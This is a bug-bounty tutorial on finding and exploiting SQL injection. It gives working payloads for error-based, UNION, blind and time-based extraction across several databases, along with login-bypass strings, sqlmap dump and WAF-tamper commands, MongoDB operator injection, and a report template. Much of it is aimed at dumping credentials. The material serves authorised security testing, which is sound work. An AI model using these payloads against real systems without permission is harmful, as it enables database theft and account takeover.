# SQL Injection

SQL injection has been around for decades and it's still in the top three bug classes by payout. Modern frameworks handle parameterization well — but legacy code, raw query builders, search filters, and anything that needs dynamic ordering or grouping still gets it wrong regularly. The key is knowing where to look and how to confirm it quickly without making noise.

**CWE:** CWE-89 | **OWASP:** A03:2021 Injection  
**Typical Payout:** $500 (Low, limited data) to $25,000+ (Critical, full DB read/write)

---

## How It Happens

When a developer builds a query by gluing user input into a string instead of using parameterized queries, the attacker's input becomes part of the SQL itself.

```sql
-- Vulnerable PHP
$query = "SELECT * FROM users WHERE username = '" . $_GET['user'] . "'";

-- Attacker sends:  admin'--
-- Resulting query:
SELECT * FROM users WHERE username = 'admin'--'
-- Everything after -- is a comment. Password check skipped.
```

---

## Step 1 — Find Injectable Parameters

Test everywhere — not just URL parameters. SQLi turns up in unexpected places:

```
URL parameters:    /products?id=5  |  /search?q=laptop  |  /sort?by=name
POST body:         login forms, search forms, filter dropdowns
JSON fields:       {"id": 5}  |  {"filter": "active", "sort": "price"}
HTTP headers:      X-Forwarded-For, User-Agent, Referer, Cookie values
XML / SOAP:        <userId>5</userId>
GraphQL args:      query { product(id: "5") { ... } }
```

The most overlooked sources: `ORDER BY` parameters, search filters, and anything that constructs a WHERE clause dynamically.

---

## Step 2 — Detect: Break the Query

Inject characters that change the SQL syntax and watch how the app responds.

```bash
TARGET="https://target.com/products?id=5"
COOKIE="Cookie: session=YOUR_SESSION"

# Single quote — most reliable first test
curl -s "$TARGET'" -H "$COOKIE" | grep -iE "sql|syntax|mysql|ora-|error|warning"

# Double quote (some DBs use it)
curl -s "${TARGET}\"" -H "$COOKIE"

# Comments
curl -s "${TARGET}--" -H "$COOKIE"
curl -s "${TARGET}#"  -H "$COOKIE"

# Math trick — if id=5 and id=6-1 return identical pages, arithmetic is executing
curl -s "$TARGET" | md5sum
curl -s "https://target.com/products?id=6-1" | md5sum
```

If you see a database error, or the math trick makes two pages identical, you've confirmed injection. Now figure out which type.

---

## Step 3 — Error-Based Extraction (When Errors Are Visible)

Error-based is the fastest. The database error message itself contains your data.

### MySQL

```sql
-- What database are we in?
?id=1 AND extractvalue(1,concat(0x7e,(SELECT database())))--

-- What version?
?id=1 AND extractvalue(1,concat(0x7e,(SELECT version())))--

-- What tables exist?
?id=1 AND extractvalue(1,concat(0x7e,(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database())))--

-- What columns does the users table have?
?id=1 AND extractvalue(1,concat(0x7e,(SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='users')))--

-- Dump credentials
?id=1 AND extractvalue(1,concat(0x7e,(SELECT group_concat(username,':',password) FROM users LIMIT 5)))--
```

### PostgreSQL

```sql
?id=1 AND 1=cast((SELECT version()) as int)--
?id=1 AND 1=cast((SELECT current_database()) as int)--
?id=1 AND 1=cast((SELECT string_agg(table_name,',') FROM information_schema.tables WHERE table_schema='public') as int)--
```

### MSSQL

```sql
?id=1 AND 1=convert(int,(SELECT @@version))--
?id=1 AND 1=convert(int,(SELECT name FROM master.dbo.sysdatabases FOR XML PATH('')))--
```

### Oracle

```sql
-- Oracle requires FROM dual — use this to detect Oracle
?id=1 AND 1=1 FROM dual--

-- Extract version
?id=1 UNION SELECT NULL,banner,NULL FROM v$version--
```

---

## Step 4 — UNION-Based Extraction (When Results Are Reflected)

Use this when you can see query results on the page but no error messages.

First, find the number of columns the original query returns:

```sql
-- Increment ORDER BY until it errors
?id=1 ORDER BY 1--
?id=1 ORDER BY 2--
?id=1 ORDER BY 3--   ← error here means 2 columns
```

Then find which column is actually rendered on the page:

```sql
?id=1 UNION SELECT 'VISIBLE',NULL--
?id=1 UNION SELECT NULL,'VISIBLE'--
```

Once you know the column count and which one renders — extract data:

```sql
-- (3 columns, column 2 is displayed)
?id=0 UNION SELECT NULL,database(),NULL--
?id=0 UNION SELECT NULL,group_concat(table_name),NULL FROM information_schema.tables WHERE table_schema=database()--
?id=0 UNION SELECT NULL,group_concat(column_name),NULL FROM information_schema.columns WHERE table_name='users'--
?id=0 UNION SELECT NULL,group_concat(username,0x3a,password),NULL FROM users--
```

Note the `id=0` — forces no legitimate results so only your injected row shows up.

---

## Step 5 — Blind Boolean-Based (No Visible Output)

When the page looks the same regardless of the query result, but behaves *slightly* differently for true vs false — use boolean-based blind.

```sql
-- True → normal page
?id=1 AND 1=1--

-- False → empty or different page
?id=1 AND 1=2--
```

If those two give different responses, extract data character by character:

```sql
-- Is the first character of the database name 'a' (ASCII 97)?
?id=1 AND ASCII(SUBSTRING(database(),1,1))=97--

-- Binary search is faster — is it above N (78)?
?id=1 AND ASCII(SUBSTRING(database(),1,1))>78--
```

This is tedious manually. Use SQLMap for blind extraction (Step 7).

---

## Step 6 — Time-Based Blind (Completely Invisible)

When you can't detect any difference in the response at all — timing is your last resort.

```sql
-- MySQL: 5-second delay if condition is true
?id=1 AND IF(1=1, SLEEP(5), 0)--
?id=1 AND IF(1=2, SLEEP(5), 0)--   ← should be instant

-- Confirm the injection works, then extract:
-- Is the first char of the database name 'a'?
?id=1 AND IF(ASCII(SUBSTRING(database(),1,1))=97, SLEEP(5), 0)--

-- PostgreSQL
?id=1; SELECT pg_sleep(5)--

-- MSSQL
?id=1; WAITFOR DELAY '0:0:5'--
```

---

## Step 7 — Authentication Bypass

Login forms are always worth testing. The classic bypass:

```
Username: admin'--
Password: anything

→ SELECT * FROM users WHERE username='admin'--' AND password='...'
  Password check is commented out. Login succeeds.
```

Other payloads to try:

```sql
admin' OR '1'='1
' OR 1=1--
admin'/*
' OR 'x'='x
```

---

## Step 8 — SQLMap

Once you've confirmed an injection point manually, SQLMap handles the rest.

```bash
# Basic detection on a GET parameter
sqlmap -u "https://target.com/products?id=5" \
  --cookie="session=YOUR_SESSION" \
  --level=3 --risk=2

# POST request
sqlmap -u "https://target.com/login" \
  --data="username=admin&password=test" \
  --cookie="session=YOUR_SESSION" \
  -p username

# From a Burp Suite saved request
sqlmap -r request.txt --level=5 --risk=3

# Dump a specific table once DB is identified
sqlmap -u "https://target.com/products?id=5" \
  --cookie="session=YOUR_SESSION" \
  -D target_db -T users --dump

# Bypass WAF with tamper scripts
sqlmap -u "https://target.com/products?id=5" \
  --tamper=space2comment,charencode,between \
  --random-agent
```

---

## Step 9 — WAF Bypass

Most WAFs block obvious patterns like `UNION SELECT`. Here's what to try:

```sql
-- Replace spaces with comments
?id=1/**/UNION/**/SELECT/**/NULL,NULL--

-- Replace spaces with URL-encoded whitespace
?id=1%09UNION%09SELECT%09NULL--   (tab)
?id=1%0aUNION%0aSELECT%0aNULL--  (newline)

-- Mix case
?id=1 uNiOn SeLeCt NULL,NULL--

-- Insert comments inside keywords
?id=1 UN/**/ION SEL/**/ECT NULL,NULL--

-- MySQL inline comment (version-based execution)
?id=1 /*!UNION*/ /*!SELECT*/ NULL,NULL--

-- Encode values as hex
-- Instead of 'users', use 0x7573657273
?id=0 UNION SELECT NULL,group_concat(username,0x3a,password),NULL FROM 0x7573657273--
```

SQLMap tamper scripts for WAF bypass:
```bash
--tamper=between          # replaces > with BETWEEN x AND y
--tamper=charencode       # URL encodes characters
--tamper=equaltolike      # replaces = with LIKE
--tamper=greatest         # replaces > with GREATEST()
--tamper=space2comment    # replaces spaces with /**/
--tamper=randomcase       # randomizes keyword casing
--tamper=multiplespaces   # adds extra spaces
```

---

## Step 10 — Second-Order SQLi

This one trips up developers who think they've secured their inserts. The payload is stored safely the first time, then executed without sanitization later.

```
1. Register username:   admin'--
2. App safely stores it (parameterized INSERT — no injection here)
3. Later, app uses the stored value in a different, unsafe query:
   UPDATE passwords SET pass='new' WHERE username='admin'--'
4. Injection fires in step 3, not step 1
```

To test: register or create resources with SQLi payloads, then trigger any downstream actions — change password, view profile, generate a report, send a message. Watch for errors or unexpected behavior.

---

## NoSQL Injection (MongoDB)

Many modern apps use MongoDB and are vulnerable to operator injection.

```bash
# Login bypass with JSON operators
curl -s -X POST "https://target.com/api/login" \
  -H "Content-Type: application/json" \
  -d '{"username": {"$gt": ""}, "password": {"$gt": ""}}'

# URL parameter injection
?user[$ne]=notadmin
?user[$regex]=admin.*
?user[$exists]=true

# Timing-based MongoDB
?username[$where]=sleep(5000)||'a'=='a'
```

---

## Checklist

```
[ ] Single quote test on all URL parameters
[ ] Same test on POST body fields — especially search and filter inputs
[ ] HTTP headers: Cookie values, User-Agent, Referer, X-Forwarded-For
[ ] Look for database errors in response (any variation from normal)
[ ] Try ORDER BY to find column count
[ ] Try UNION SELECT for reflection
[ ] No errors, no reflection? → boolean-based (AND 1=1 vs AND 1=2)
[ ] No response difference? → time-based (SLEEP / WAITFOR)
[ ] Run SQLMap on confirmed injectable endpoints
[ ] Test login form for authentication bypass
[ ] Test any search field for second-order injection
[ ] Check GraphQL arguments, REST filter params, sort/order parameters
[ ] MongoDB? Try $gt, $ne, $regex, $where operator injection
```

---

## Report Template

```
Title: SQL Injection on /products?id= — full database read access

Severity: Critical

Steps to Reproduce:
1. Navigate to https://target.com/products?id=1'
2. Observe SQL error in response:
   "You have an error in your SQL syntax near '1''"
3. Confirm column count:
   /products?id=1 ORDER BY 3--  → no error
   /products?id=1 ORDER BY 4--  → error  (3 columns confirmed)
4. Extract database name:
   /products?id=0 UNION SELECT NULL,database(),NULL--
   Response shows:  targetdb
5. Dump credentials:
   /products?id=0 UNION SELECT NULL,group_concat(username,0x3a,password),NULL FROM users--
   Response shows:  admin:$2y$10$[hash], john:$2y$10$[hash]

Impact:
Unauthenticated attacker has full read access to the database.
User credentials, PII, and all application data are accessible.

Evidence:
[screenshots / curl output]
```
